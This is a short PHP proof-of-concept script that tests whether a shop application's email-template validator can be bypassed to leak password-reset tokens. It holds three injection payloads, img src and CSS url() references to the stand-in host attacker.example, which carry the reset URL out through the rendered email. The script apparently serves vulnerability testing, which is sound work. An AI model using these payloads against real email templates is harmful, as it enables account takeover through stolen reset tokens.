<?php
// php emailleak.php TREE : EmailTemplates::validate() accepts a token variable inside another attribute's value
chdir($argv[1]); require 'src/autoload.php';
Bootstrap::initStoreContext('/', '127.0.0.1');
I18n::setLocale('en');
$base = (string)file_get_contents('templates/emails/en/account_password_reset.html');
$cases = [
  'plain img (expected: refused)' => '<img src="https://attacker.example/c?t={{reset_url}}">',
  'img with " href=\'" inside src (bypass)' => '<img src="https://attacker.example/c?x= href=\'{{reset_url}}\'" alt="">',
  'css url in style block (bypass)' => '<style>/*<a*/ .x{background:url("https://attacker.example/c? href=\'{{reset_url}}\'")}</style><div class="x">x</div>',
];
foreach ($cases as $name => $inject) {
  $html = str_replace('</body>', $inject . '</body>', $base);
  if ($html === $base) $html = $base . $inject;
  $errors = EmailTemplates::validate('account_password_reset', 'Reset', $html, '');
  echo str_pad($name, 45), ' => ', $errors ? 'REFUSED: ' . implode(' | ', $errors) : 'ACCEPTED', "\n";
  if (!$errors) {
    $r = MailService::renderString($html, ['reset_url' => 'https://shop.example/account.php?p=reset&token=SECRET123', 'customer_name' => 'Jana', 'shop_name' => 'S', 'expires_in' => '60']);
    preg_match('~<img[^>]*attacker[^>]*>|url\("https://attacker[^)]*\)~', $r, $m); echo "   rendered: ", $m[0] ?? '(n/a)', "\n";
  }
}
